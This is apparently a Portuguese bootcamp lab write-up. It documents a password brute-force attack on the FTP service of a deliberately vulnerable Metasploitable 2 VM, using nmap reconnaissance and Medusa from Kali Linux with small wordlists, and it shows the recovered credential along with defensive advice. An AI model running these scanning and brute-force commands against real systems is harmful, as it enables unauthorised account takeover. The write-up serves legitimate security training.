# Ataque de Força Bruta de Senhas com Medusa e Kali Linux

Projeto do bootcamp **Santander Cibersegurança (DIO)**. O objetivo é demonstrar, em um
laboratório **isolado e controlado**, um ataque de força bruta de senhas usando a ferramenta
**Medusa** no **Kali Linux**, tendo como alvo a máquina virtual **Metasploitable 2**, que é
propositalmente vulnerável e serve justamente para treino de segurança ofensiva.

> ⚠️ **Aviso ético e de segurança:** todo o teste foi feito em uma rede virtual isolada
> (Host-only), entre máquinas virtuais do meu próprio computador. A Metasploitable é uma VM
> criada para estudo e **nunca deve ser exposta à internet ou a uma rede não confiável**.
> Técnicas de força bruta só devem ser usadas em sistemas próprios ou com autorização explícita.

---

## 1. Ambiente do laboratório

| Componente | Descrição |
|---|---|
| Host | Windows 11 + Oracle VirtualBox |
| Atacante | Kali Linux |
| Alvo | Metasploitable 2 |
| Rede | Host-only (VirtualBox Host-Only Ethernet Adapter) — isolada da internet, faixa `192.168.56.0/24` |

As duas VMs ficam na mesma rede Host-only, o que permite que o Kali enxergue a Metasploitable
sem expor nada à internet.

> *(Espaço para print: tela do VirtualBox com as duas VMs e a configuração de rede Host-only)*

---

## 2. Reconhecimento com Nmap

Primeiro descobri o IP do alvo e quais serviços estavam abertos.

```bash
# Descobrir os hosts vivos na rede host-only
nmap -sn 192.168.56.0/24

# Levantar os serviços e versões do alvo
nmap -sV 192.168.56.101
```

O alvo (Metasploitable) respondeu no IP **192.168.56.101**, com vários serviços abertos, entre eles:

- **21/tcp — FTP** (vsftpd)
- **22/tcp — SSH** (OpenSSH)
- **80/tcp — HTTP** (Apache)
- **139/445 — Samba**

> *(Espaço para print: saída do `nmap -sV` mostrando o IP e os serviços)*

---

## 3. Criação das wordlists

Criei duas listas simples: uma de usuários e uma de senhas. Usei o editor **nano**
(um nome por linha), salvando com `Ctrl+O` e saindo com `Ctrl+X`.

`user.txt`
```
msfadmin
user
admin
root
```

`senhas.txt`
```
msfadmin
password
123456
admin
root
```

> *(Espaço para print: conteúdo das wordlists, ex.: `cat user.txt` e `cat senhas.txt`)*

---

## 4. Ataque de força bruta com o Medusa (FTP)

```bash
medusa -h 192.168.56.101 -U user.txt -P senhas.txt -M ftp -t 6 -f
```

Explicação dos parâmetros usados:

| Parâmetro | Função |
|---|---|
| `-h` | IP do host alvo |
| `-U` | arquivo com a lista de **usuários** (use `-u` para um único usuário) |
| `-P` | arquivo com a lista de **senhas** (use `-p` para uma única senha) |
| `-M` | **módulo**/serviço a atacar (`ftp`, `ssh`, `http`...) |
| `-t` | número de **threads** (tentativas em paralelo) |
| `-f` | **para** assim que encontrar a primeira credencial válida |

---

## 5. Resultado

O Medusa testou as combinações de usuário e senha e encontrou uma credencial válida:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Ou seja, o login **msfadmin / msfadmin** foi descoberto por força bruta no serviço FTP.

> *(Espaço para print: terminal do Medusa com a linha `ACCOUNT FOUND ... [SUCCESS]`)*

---

## 6. Como se proteger desse tipo de ataque

O laboratório mostra por que força bruta funciona quando há senhas fracas e serviços expostos.
Boas práticas de defesa:

- Usar **senhas fortes e únicas** e, de preferência, **autenticação multifator (MFA)**.
- **Bloquear a conta** ou aplicar atraso após várias tentativas falhas (ex.: `fail2ban`).
- Limitar tentativas de login (rate limiting) e registrar/monitorar logs de acesso.
- Desabilitar serviços e contas que não são necessários.
- Manter os softwares **atualizados** (a Metasploitable usa versões antigas e vulneráveis de propósito).

---

## 7. Conclusão e aprendizados

Com este projeto pratiquei o fluxo básico de um teste de intrusão em ambiente controlado:
**reconhecimento** (Nmap), **preparação de wordlists** e **ataque de força bruta** (Medusa),
chegando a uma credencial válida. Também reforcei a importância de fazer isso apenas em
ambiente isolado e autorizado, e entendi na prática por que senhas fracas e serviços expostos
são um risco real de segurança.
